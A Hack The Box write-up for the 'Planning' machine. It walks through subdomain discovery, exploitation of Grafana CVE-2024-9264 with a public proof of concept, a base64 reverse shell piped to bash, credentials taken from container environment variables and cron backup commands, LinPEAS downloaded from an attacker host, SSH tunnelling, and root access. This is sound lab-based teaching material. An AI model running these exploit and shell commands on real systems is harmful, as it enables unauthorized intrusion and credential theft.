# Planning - Hack The Box Write-up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Planning  
**Difficulty:** Easy  
**Operating System:** Linux  
**Attack Techniques:** Subdomain Enumeration, Credential Reuse, Grafana Exploitation, Docker Enumeration, SSH Tunneling, Credential Discovery, Privilege Escalation

---

## 1. Machine Overview
![](images/22.png)
The Planning machine provides initial credentials for an account that can be used during the assessment.

| Detail | Value |
|---|---|
| Target | Planning |
| Operating System | Linux |
| Difficulty | Easy |
| Initial Username | `admin` |
| Initial Password | `0D5oT70Fq13EvB5r` |
| Open Ports | 22, 80 |

The objective is to enumerate the exposed services, identify an entry point, obtain access to the host, and eventually escalate privileges to root.

## 2. Initial Reconnaissance

### Port Scanning

I started with a comprehensive TCP scan to identify the available services and their versions.

```bash
iamwhoiam@stp369:~/HTB/Planning$ nmap -sC -sV -vvv -p- <TARGET_IP>
```

The scan identified two accessible services:

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 80 | HTTP | nginx 1.24.0 Ubuntu |

The HTTP service presents an educational website, while SSH provides a potential route for remote access.

Before continuing, I added the target hostname to the local hosts file.

```bash
iamwhoiam@stp369:~/HTB/Planning$ echo "<TARGET_IP> planning.htb" | sudo tee -a /etc/hosts
```

## 3. Web Enumeration

### Port 80 - HTTP

I opened `http://planning.htb` in the browser. The website appeared to be an online education platform named Edukate.

A quick inspection of the page source did not reveal anything immediately useful.

### Directory Enumeration

Next, I used FFUF to discover publicly accessible directories.

```bash
iamwhoiam@stp369:~/HTB/Planning$ ffuf -u http://planning.htb/FUZZ -w /usr/share/wordlists/dirb/big.txt -t 500
```

Some of the discovered paths were:

| Directory | HTTP Status |
|---|---|
| `/css` | 301 |
| `/img` | 301 |
| `/js` | 301 |
| `/lib` | 301 |

These directories mainly contained website resources and did not provide an obvious entry point.

### Subdomain Enumeration

Since directory enumeration did not reveal much, I moved on to virtual-host discovery.

```bash
iamwhoiam@stp369:~/HTB/Planning$ ffuf -u http://planning.htb/ -w dns-Jhaddix.txt -H "Host: FUZZ.planning.htb" -fs 178
```

This revealed an interesting subdomain:

```text
grafana
```

I added it to `/etc/hosts` so that it could be accessed directly.

```bash
iamwhoiam@stp369:~/HTB/Planning$ echo "<TARGET_IP> grafana.planning.htb" | sudo tee -a /etc/hosts
```

## 4. Grafana Discovery

Browsing to `http://grafana.planning.htb` displayed a Grafana login page.

The machine description had already provided credentials, so I tested them against the newly discovered service.

**Credentials:**

```text
Username: admin
Password: 0D5oT70Fq13EvB5r
```

The login succeeded, giving access to the Grafana dashboard.

After identifying the Grafana instance, I checked its version through the available application information. It was running **Grafana 11.0.0**.

## 5. Exploiting Grafana - CVE-2024-9264

Further research led me to **CVE-2024-9264**, a vulnerability affecting certain Grafana versions. The issue involves DuckDB functionality and can allow authenticated users to execute commands on a vulnerable instance under the relevant conditions.

I used the following public proof of concept:

Repository: https://github.com/nollium/CVE-2024-9264

### Testing Command Execution

First, I tested whether the vulnerability was exploitable by running a basic identity command.

```bash
iamwhoiam@stp369:~/HTB/Planning$ python CVE-2024-9264.py -u admin -p '0D5oT70Fq13EvB5r' -c 'whoami' http://grafana.planning.htb/
```

The output confirmed that the command was executed:

```text
[+] Logged in as admin:0D5oT70Fq13EvB5r
[+] Executing command: whoami
[+] Successfully ran duckdb query:
[+] SELECT 1;install shellfs from community;LOAD shellfs;SELECT * FROM read_csv('whoami >/tmp/grafana_cmd_output 2>&1 |'):
[+] Successfully ran duckdb query:
[+] SELECT content FROM read_blob('/tmp/grafana_cmd_output'):
root
```

Interestingly, the command was executed with root privileges inside the Grafana container.

### Obtaining a Reverse Shell

With command execution confirmed, I prepared a reverse shell payload.

I started a Netcat listener on the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Planning$ nc -lvnp 9001
```

Then I executed the payload through the vulnerable Grafana instance:

```bash
iamwhoiam@stp369:~/HTB/Planning$ python CVE-2024-9264.py -u admin -p '0D5oT70Fq13EvB5r' -c 'echo <BASE64_REVERSE_SHELL> | base64 -d | bash' http://grafana.planning.htb/
```

The callback provided an interactive shell inside the Grafana environment.

## 6. Initial Access and Docker Enumeration

At first, I started checking the environment for possible privilege-escalation paths. However, the enumeration results did not reveal the expected host-level information.

While inspecting the filesystem root, I noticed a file named:

```text
/.dockerenv
```

This indicated that the current shell was running inside a Docker container rather than directly on the underlying host.

### Environment Variable Enumeration

I inspected the environment variables to identify potentially useful configuration values.

```bash
root@grafana:~# env
```

Among the returned variables, the following entries were particularly interesting:

```text
GF_SECURITY_ADMIN_PASSWORD=RioTecRANDEntANT!
GF_SECURITY_ADMIN_USER=enzo
GF_PATHS_HOME=/usr/share/grafana
GF_PATHS_DATA=/var/lib/grafana
GF_PATHS_CONFIG=/etc/grafana/grafana.ini
```

The environment exposed another set of credentials:

```text
Username: enzo
Password: RioTecRANDEntANT!
```

I tested these credentials through SSH.

```bash
iamwhoiam@stp369:~/HTB/Planning$ ssh enzo@planning.htb
```

The login was successful, providing access to the actual host as `enzo`.

### Retrieving the User Flag

After logging in, I checked the user's home directory.

```bash
enzo@planning:~$ cat user.txt
```

The user flag was obtained.

## 7. Host Enumeration

With access to the host, I continued the enumeration to identify possible privilege-escalation opportunities.

I transferred and executed LinPEAS to automate the initial checks.

On the attacker machine, I hosted the script:

```bash
iamwhoiam@stp369:~/HTB/Planning$ python3 -m http.server 8000
```

From the target machine, I downloaded and executed it:

```bash
enzo@planning:~$ curl http://<ATTACKER_IP>:8000/linpeas.sh -o /tmp/linpeas.sh
enzo@planning:~$ chmod +x /tmp/linpeas.sh
enzo@planning:~$ /tmp/linpeas.sh
```

Two findings caught my attention:

1. A service was listening locally on port `8000`.
2. LinPEAS identified a database-like file at `/opt/crontabs/crontab.db`.

The file appeared to contain scheduled task definitions.

### Inspecting the Scheduled Tasks

I used `jq` to format the contents of the database.

```bash
enzo@planning:~$ cat /opt/crontabs/crontab.db | jq
```

One of the entries contained a particularly interesting backup command:

```json
{
  "name": "Grafana backup",
  "command": "/usr/bin/docker save root_grafana -o /var/backups/grafana.tar && /usr/bin/gzip /var/backups/grafana.tar && zip -P P4ssw0rdS0pRi0T3c /var/backups/grafana.tar.gz.zip /var/backups/grafana.tar.gz && rm /var/backups/grafana.tar.gz",
  "schedule": "@daily",
  "stopped": false
}
```

Another scheduled task was configured as follows:

```json
{
  "name": "Cleanup",
  "command": "/root/scripts/cleanup.sh",
  "schedule": "* * * * *",
  "stopped": false
}
```

The backup task revealed a password used to protect the ZIP archive:

```text
P4ssw0rdS0pRi0T3c
```

The second task also showed that a cleanup script was executed from the root user's directory.

I initially considered modifying the scheduled-task database, but my current account did not have the necessary permissions.

Instead, I returned to the previously discovered local service on port `8000`.

## 8. Accessing the Internal Service

Since port `8000` was listening locally on the target, I used SSH local port forwarding to access it from my attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Planning$ ssh -L 8000:127.0.0.1:8000 enzo@planning.htb
```

With the tunnel established, I opened the following address in my browser:

```text
http://127.0.0.1:8000
```

This exposed an internal administration interface.

The login page required another set of credentials. The passwords discovered earlier did not work, so I revisited the scheduled-task information.

The backup command contained the password:

```text
P4ssw0rdS0pRi0T3c
```

After testing it with the appropriate username, I successfully authenticated to the internal interface.

The credentials were:

```text
Username: root
Password: P4ssw0rdS0pRi0T3c
```

## 9. Root Access

Once authenticated to the internal administration interface, I investigated its functionality and identified a way to execute a command through the scheduled-task mechanism.

I used this functionality to establish a connection back to my attacker machine.

I started another Netcat listener:

```bash
iamwhoiam@stp369:~/HTB/Planning$ nc -lvnp 9002
```

After triggering the command through the interface, a connection was received.

I verified the current account:

```bash
root@planning:~# id
uid=0(root) gid=0(root) groups=0(root)
```

The output confirmed that I had obtained root-level access to the host.

Finally, I retrieved the root flag:

```bash
root@planning:~# cat /root/root.txt
```
![](images/2.png)
**Root flag obtained.**

---

## 10. Attack Path Summary

1. Scanned the target and identified SSH and HTTP.
2. Enumerated the web application and discovered `grafana.planning.htb`.
3. Authenticated to Grafana using the supplied credentials.
4. Identified Grafana 11.0.0 and exploited CVE-2024-9264.
5. Obtained command execution inside the Grafana Docker container.
6. Discovered credentials in environment variables.
7. Logged in to the host through SSH as `enzo`.
8. Enumerated scheduled tasks and discovered a backup password.
9. Forwarded the internal port 8000 through SSH.
10. Used the discovered password to authenticate to the internal administration interface.
11. Abused its command-execution functionality to obtain a root shell.

## 11. Security Lessons

- **Subdomain Enumeration:** Virtual-host discovery can expose services that are not linked from the main website.
- **Credential Reuse:** Supplied credentials and credentials stored in environment variables may provide access to additional services.
- **Grafana Security:** Keep Grafana updated and restrict access to vulnerable functionality.
- **Container Isolation:** A compromised container should not automatically provide an easy path to the host.
- **Sensitive Environment Variables:** Application passwords should not be exposed through environment variables unnecessarily.
- **Scheduled Task Security:** Protect task databases and administrative interfaces against unauthorized access.
- **Password Exposure:** Passwords embedded in scripts or backup commands can become an unintended source of credentials.

**Disclaimer:** This write-up is intended for educational purposes and documents exploitation within an authorized Hack The Box lab environment.
